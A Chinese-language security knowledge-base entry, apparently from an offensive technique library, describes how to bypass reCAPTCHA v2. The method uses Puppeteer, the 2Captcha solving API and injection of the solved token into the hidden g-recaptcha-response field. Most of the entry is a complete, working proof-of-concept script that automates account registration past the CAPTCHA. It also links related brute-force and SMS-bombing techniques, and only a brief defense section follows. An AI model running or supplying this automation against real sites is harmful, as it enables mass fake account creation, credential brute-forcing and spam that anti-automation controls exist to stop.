---
id: web-generic-auth-recaptcha-v2-puppeteer-2captcha-token-injection
title: reCAPTCHA v2 自动化绕过：Puppeteer 驱动浏览器 + 2Captcha API 两步取 token 注入隐藏 g-recaptcha-response，slowMo 规避页面竞态
type: scenario
domain: web
path: web/generic/auth
technique: recaptcha-v2-puppeteer-2captcha-token-injection
tags:
- captcha
- recaptcha
- captcha-bypass
- 2captcha
- puppeteer
- headless-chrome
- automation
- anti-automation
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1367
  verified_at: '2026-12-18T16:06:42+08:00'
  notes: 已对照原文全文与截图（07 data-sitekey div、10 自动化提交无 captcha）核对：Puppeteer headless:false/defaultViewport:null/slowMo:10、页面竞态（第二密码框聚焦后才渲染 reCAPTCHA）、约 10 轮挑战才绿勾、2Captcha in.php method=userrecaptcha/googlekey/pageurl/json=1 → res.php 轮询（15-45 秒；retries 30/interval 1500/delay 15000）、page.evaluate 注入 g-recaptcha-response innerHTML 均与原文一致；原文 sitekey 与 reddit 站点已替换为 <data-sitekey>/<target> 占位，未带来源 URL/作者；原文无版本/CVE 未设正确。
url: /docs/web/generic/auth/web-generic-auth-recaptcha-v2-puppeteer-2captcha-token-injection/
draft: false
kb_aliases:
- reCAPTCHA v2 绕过
- 2Captcha 打码 reCAPTCHA
- Puppeteer 绕过验证码
- g-recaptcha-response token 注入
- userrecaptcha API
- Headless Chrome 绕过验证码
---

## 一句话结论

对带 reCAPTCHA v2 的注册/登录页，可用 Puppeteer 驱动真实 Chrome 自动填表，把页面 `data-sitekey` 交给 2Captcha 的 `userrecaptcha` 接口轮询拿到 token，再用 `page.evaluate` 把 token 写进隐藏的 `g-recaptcha-response` textarea 并提交；自动化浏览器触发竞态（页面尚未渲染 reCAPTCHA 就提交）时，用 Puppeteer 的 `slowMo` 放慢操作解决。

## 原理

- reCAPTCHA v2 流程：页面嵌入带 `data-sitekey` 的 div（`<div class="c-form-group g-recaptcha" data-sitekey="...">`），Google 脚本渲染 iframe；验证通过后把 token 填入隐藏的 `<textarea id="g-recaptcha-response" name="g-recaptcha-response" style="display:none">`，表单提交时服务端拿 token 向 Google 校验。
- 服务端只校验 token 是否有效，不关心 token 如何获得——因此可把求解外包给打码平台，再把 token 写回隐藏字段即可通过。
- 2Captcha 两步 API：POST `http://2captcha.com/in.php`，表单 `method=userrecaptcha`、`key=<API key>`、`googlekey=<data-sitekey>`、`pageurl=<含 captcha 的页面 URL>`、`json=1` → 返回 `request` ID；再轮询 `http://2captcha.com/res.php?key=...&action=get&id=<id>&json=1` 直到返回 token（未就绪返回 `CAPTCHA_NOT_READY`；reCAPTCHA v2 约 15-45 秒，图像验证码几乎即时）。
- 注入：token 在隐藏 textarea 中，`.type()` 无法输入不可见元素，需 `page.evaluate('document.getElementById("g-recaptcha-response").innerHTML="<token>";')`（或先把元素改成可见）。
- 竞态：该页面在第二个密码框聚焦后才加载 reCAPTCHA；自动化操作速度远超人工，会在 Google 脚本就绪前提交导致失败（看不到 captcha）。`puppeteer.launch({slowMo: 10})` 给每个操作加固定延迟即可。
- 反自动化识别：Puppeteer 默认 Chromium 会被 reCAPTCHA 识别为自动化（可能连续多轮图片挑战，文中经历约 10 轮才得到绿色勾）；用 `headless:false` 观察/操作。

## 触发条件

- 目标登录/注册/评论等提交由 reCAPTCHA v2 保护。
- 能从 DOM 拿到 `data-sitekey`。
- 拥有打码平台 API key 与余额（2Captcha 等）。
- 服务端仅校验 reCAPTCHA token，未叠加更强反自动化（行为、设备指纹、手机号绑定等）。

## 利用步骤

1. 安装 `puppeteer`、`request-promise-native`、`promise-poller`；`puppeteer.launch({headless:false, slowMo:10, defaultViewport:null})`。
2. `page.goto(目标页)`，从 DOM 取 `data-sitekey`（DevTools 搜 `data-sitekey` 或看 iframe src 的 k= 参数）。
3. 调 2Captcha `in.php`（`method=userrecaptcha`、`googlekey=sitekey`、`pageurl`、`key`、`json=1`）拿 request id。
4. `page.type` 填用户名/密码等表单字段。
5. 先等约 15 秒，再以 1.5 秒间隔轮询 `res.php?action=get&id=<id>&json=1`（最多约 30 次）直到拿到 token。
6. `page.evaluate('document.getElementById("g-recaptcha-response").innerHTML="<token>";')` 注入 token。
7. 点击提交按钮（如 `#register-form button[type=submit]`）完成注册/登录。
8. 若看不到 CAPTCHA 或提交异常：加 `slowMo` 延迟/等 iframe 就绪再操作。

## PoC

```js
const puppeteer = require('puppeteer');
const request = require('request-promise-native');
const poll = require('promise-poller').default;

const siteDetails = { sitekey: '<data-sitekey>', pageurl: 'https://<target>/login' };
const apiKey = '<2Captcha API key>';
const chromeOptions = { headless: false, slowMo: 10, defaultViewport: null };

(async function main() {
  const browser = await puppeteer.launch(chromeOptions);
  const page = await browser.newPage();
  await page.goto(siteDetails.pageurl);

  const requestId = await initiateCaptchaRequest(apiKey);
  await page.type('#user_reg', 'user');
  await page.type('#passwd_reg', 'P@ssw0rd');
  await page.type('#passwd2_reg', 'P@ssw0rd');

  const response = await pollForRequestResults(apiKey, requestId);
  await page.evaluate(`document.getElementById("g-recaptcha-response").innerHTML="${response}";`);
  page.click('#register-form button[type=submit]');
})();

async function initiateCaptchaRequest(apiKey) {
  const formData = { method: 'userrecaptcha', googlekey: siteDetails.sitekey, key: apiKey, pageurl: siteDetails.pageurl, json: 1 };
  const response = await request.post('http://2captcha.com/in.php', { form: formData });
  return JSON.parse(response).request;
}
async function pollForRequestResults(key, id, retries = 30, interval = 1500, delay = 15000) {
  await new Promise(r => setTimeout(r, delay));
  return poll({
    taskFn: async () => {
      const raw = await request.get(`http://2captcha.com/res.php?key=${key}&action=get&id=${id}&json=1`);
      const resp = JSON.parse(raw);
      if (resp.status === 0) throw resp.request;
      return resp.request;
    },
    interval, retries
  });
}
```

## 变体与关联

- 变体：2Captcha 对 hCaptcha/FunCaptcha 等方法名与参数（如 `method=hcaptcha`）不同；图像字符验证码可用本地 OCR/ddddocr。
- 变体：token 注入后可 `page.evaluate` 直接提交表单/发 API，不依赖页面按钮。
- 关联：[[web-generic-auth-captcha-ocr-username-enum-bruteforce]]（OCR 识别图形验证码爆破）、[[web-generic-auth-selenium-browser-automation-login-bruteforce]]（Selenium 自动化登录爆破）、[[web-generic-auth-aj-captcha-blockpuzzle-secretkey-automation-bypass-sms-bomb]]（滑块型 AJ-Captcha 自动化）、[[tools-burp-macro-cph-captcha-uuid-json-bruteforce]]（Burp 验证码自动回填）。
- 边界：reCAPTCHA Enterprise 校验 hostname/action/score、token 一次性且短效、叠加设备指纹/行为检测/强制手机验证时失效。

## 检测与防御

- 服务端用 reCAPTCHA Enterprise 校验 token 的 action、hostname、score；token 一次性、短有效期。
- 检测自动化：同 IP/指纹批量注册；操作时序异常（type/click 过快）；无头/自动化指纹；对打码平台 IP 段限速/封禁。
- 关键业务加设备指纹、手机验证、限速与风控评分。
